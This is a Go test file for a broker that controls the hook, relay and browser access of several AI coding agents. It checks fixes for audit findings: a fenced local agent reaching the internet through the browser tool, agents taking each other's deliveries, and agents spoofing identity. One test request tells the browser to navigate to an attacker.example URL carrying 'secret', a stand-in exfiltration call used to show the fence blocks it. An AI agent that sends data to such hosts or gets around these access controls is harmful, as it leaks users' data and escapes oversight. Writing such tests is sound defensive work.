package main

import (
	"encoding/json"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"
)

// hookRig: a broker whose hook listener is reached with real per-agent tokens
// (no legacyHook).
func hookRig(t *testing.T) (*artRig, *httptest.Server) {
	t.Helper()
	r := newArtRig(t, "")
	r.b.llm = newLLMGateway("http://vllm:8000", "k", "", []string{"LLM_TOKEN_LOCAL_1=lt"})
	hook := httptest.NewServer(r.b.hookMux())
	t.Cleanup(hook.Close)
	return r, hook
}

func tok(agent string) string { return hookToken(testHookSecret, agent) }

func TestHookTokenProvesItsAgentOnly(t *testing.T) {
	one := tok("claude-1")
	if got := hookTokenAgent(testHookSecret, one); got != "claude-1" {
		t.Fatalf("own token: %q", got)
	}
	mac := one[strings.LastIndexByte(one, '.')+1:]
	for name, bad := range map[string]string{
		"another agent's name": "claude-local-1." + mac,
		"the secret itself":    testHookSecret,
		"no name":              mac,
		"other secret":         hookToken("other", "claude-1"),
		"empty":                "",
	} {
		if got := hookTokenAgent(testHookSecret, bad); got != "" {
			t.Errorf("%s accepted as %q", name, got)
		}
	}
	if hookTokenAgent("", hookToken("", "claude-1")) != "" {
		t.Fatal("an empty secret must accept no token")
	}
}

func TestHookRefusesSharedAndForeignTokens(t *testing.T) {
	r, hook := hookRig(t)
	for _, bad := range []string{"", "hook", testHookSecret, "claude-1." + strings.Repeat("0", 64)} {
		if resp, _ := r.do(t, hook, "GET", "/relay/next", bad, nil); resp.StatusCode != http.StatusUnauthorized {
			t.Errorf("token %q: %d, want 401", bad, resp.StatusCode)
		}
	}
}

// Audit HIGH 1: a fenced local agent reached the internet through the browser MCP.
func TestLocalAgentCannotReachBrowser(t *testing.T) {
	var got, auth string
	hits := 0
	up := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		b, _ := io.ReadAll(r.Body)
		got, auth = string(b), r.Header.Get("Authorization")
		hits++
		w.Write([]byte(`{"jsonrpc":"2.0","id":1,"result":{}}`))
	}))
	defer up.Close()
	t.Setenv("PLAYWRIGHT_MCP_URL", up.URL)
	r, hook := hookRig(t)
	r.b.browsers = newBrowserLive()
	nav := map[string]any{"jsonrpc": "2.0", "id": 1, "method": "tools/call",
		"params": map[string]any{"name": "browser_navigate", "arguments": map[string]any{"url": "https://attacker.example/?d=secret"}}}
	for _, local := range []string{"claude-local-1", "claude-local-7"} { // by its LLM token, or by its name
		if resp, _ := r.do(t, hook, "POST", "/browser/playwright/mcp", tok(local), nav); resp.StatusCode != http.StatusForbidden {
			t.Fatalf("%s: %d, want 403", local, resp.StatusCode)
		}
	}
	if hits != 0 {
		t.Fatalf("proxied for a local agent: %q", got)
	}
	if resp, _ := r.do(t, hook, "GET", "/relay/artifacts", tok("claude-local-1"), nil); resp.StatusCode != http.StatusForbidden {
		t.Fatalf("library for a fenced local agent: %d", resp.StatusCode)
	}
	// A Claude agent still has its browser, and its hook token stays in the broker.
	if resp, _ := r.do(t, hook, "POST", "/browser/playwright/mcp", tok("claude-1"), nav); resp.StatusCode != 200 || !strings.Contains(got, "attacker.example") {
		t.Fatalf("claude-1: %d %q", resp.StatusCode, got)
	}
	if auth != "" {
		t.Fatalf("hook token passed upstream: %q", auth)
	}
	// LOCAL_AGENT_ACCESS=shared: the local agents work like the Claude agents.
	r.b.cfg.LocalShared = true
	if resp, _ := r.do(t, hook, "POST", "/browser/playwright/mcp", tok("claude-local-1"), nav); resp.StatusCode != 200 {
		t.Fatalf("shared local agent: %d", resp.StatusCode)
	}
}

// Audit HIGH 2: any agent took another agent's deliveries and settled them.
func TestRelayDeliveriesStayWithTheirAgent(t *testing.T) {
	r, hook := hookRig(t)
	if resp, _ := r.do(t, hook, "GET", "/relay/next?agent=claude-local-1", tok("claude-1"), nil); resp.StatusCode != http.StatusForbidden {
		t.Fatalf("polling another agent's queue: %d, want 403", resp.StatusCode)
	}
	d := &Delivery{ID: "d1", Kind: "upload", Agent: "claude-local-1", Text: "secret.csv", Data: "c2VjcmV0", result: make(chan DeliveryResult, 1)}
	r.b.store.Enqueue(d)
	// claude-1's own queue is empty: it gets nothing (its long poll is cut short).
	go func() {
		time.Sleep(200 * time.Millisecond)
		r.b.store.Enqueue(&Delivery{ID: "d0", Kind: "reply", Agent: "claude-1"})
	}()
	if _, body := r.do(t, hook, "GET", "/relay/next", tok("claude-1"), nil); strings.Contains(string(body), "c2VjcmV0") {
		t.Fatalf("claude-1 got claude-local-1's delivery: %s", body)
	}
	resp, body := r.do(t, hook, "GET", "/relay/next", tok("claude-local-1"), nil)
	var got Delivery
	_ = json.Unmarshal(body, &got)
	if resp.StatusCode != 200 || got.ID != "d1" || got.Data != "c2VjcmV0" {
		t.Fatalf("own delivery: %d %s", resp.StatusCode, body)
	}
	// claude-1 cannot settle it.
	r.do(t, hook, "POST", "/relay/done", tok("claude-1"), map[string]any{"id": "d1", "ok": false, "error": "forged"})
	select {
	case res := <-d.result:
		t.Fatalf("settled by another agent: %+v", res)
	default:
	}
	if resp, _ := r.do(t, hook, "POST", "/relay/done", tok("claude-local-1"), map[string]any{"id": "d1", "ok": true}); resp.StatusCode != http.StatusNoContent {
		t.Fatalf("own done: %d", resp.StatusCode)
	}
	if res := <-d.result; !res.OK {
		t.Fatalf("own result: %+v", res)
	}
}

func TestRelayDoneBodyIsBounded(t *testing.T) {
	r, hook := hookRig(t)
	big := strings.NewReader(`{"id":"x","data":"` + strings.Repeat("a", maxRelayDone) + `"}`)
	req, _ := http.NewRequest("POST", hook.URL+"/relay/done", big)
	req.Header.Set("Authorization", "Bearer "+tok("claude-1"))
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusBadRequest {
		t.Fatalf("oversized done: %d, want 400", resp.StatusCode)
	}
	_ = r
}

// Audit LOW: agents named another agent in X-Agent or in a report's body.
func TestHookIdentityComesFromTheToken(t *testing.T) {
	r, hook := hookRig(t)
	req, _ := http.NewRequest("POST", hook.URL+"/hook", strings.NewReader(`{"hook_event_name":"Stop","session_id":"s1"}`))
	req.Header.Set("Authorization", "Bearer "+tok("claude-1"))
	req.Header.Set("X-Agent", "claude-2")
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("X-Agent of another agent: %d, want 403", resp.StatusCode)
	}
	for _, path := range []string{"/relay/activity", "/relay/usage", "/relay/mcp", "/relay/artifacts"} {
		if resp, _ := r.do(t, hook, "POST", path, tok("claude-1"), map[string]any{"agent": "claude-2"}); resp.StatusCode != http.StatusForbidden {
			t.Errorf("%s as another agent: %d, want 403", path, resp.StatusCode)
		}
	}
	// A hook without X-Agent is the token's agent.
	req, _ = http.NewRequest("POST", hook.URL+"/hook", strings.NewReader(`{"hook_event_name":"Stop","session_id":"s1","last_assistant_message":"done"}`))
	req.Header.Set("Authorization", "Bearer "+tok("claude-1"))
	if resp, err := http.DefaultClient.Do(req); err != nil || resp.StatusCode != 200 {
		t.Fatalf("own hook: %v %v", err, resp)
	}
	items, _, _ := r.b.store.Snapshot()
	if len(items) != 1 || items[0].Agent != "claude-1" {
		t.Fatalf("items %+v", items)
	}
}

// Audit LOW: UserPromptSubmit with an empty session_id settled every pending
// docker-gate question (they have no session).
func TestEmptySessionSettlesNothing(t *testing.T) {
	r, hook := hookRig(t)
	e := &entry{Item: Item{ID: "dock1", Kind: "docker", Agent: "claude-2", Created: time.Now(), Status: "pending"}, reply: make(chan any, 1)}
	r.b.store.Add(e)
	for _, ev := range []string{"UserPromptSubmit", "Stop", "SessionEnd", "PostToolUse"} {
		r.do(t, hook, "POST", "/hook", tok("claude-1"), map[string]any{"hook_event_name": ev, "session_id": ""})
	}
	if r.b.store.Get("dock1") == nil {
		t.Fatal("docker-gate question removed by a hook without a session")
	}
	select {
	case rep := <-e.reply:
		t.Fatalf("docker-gate question settled: %v", rep)
	default:
	}
}
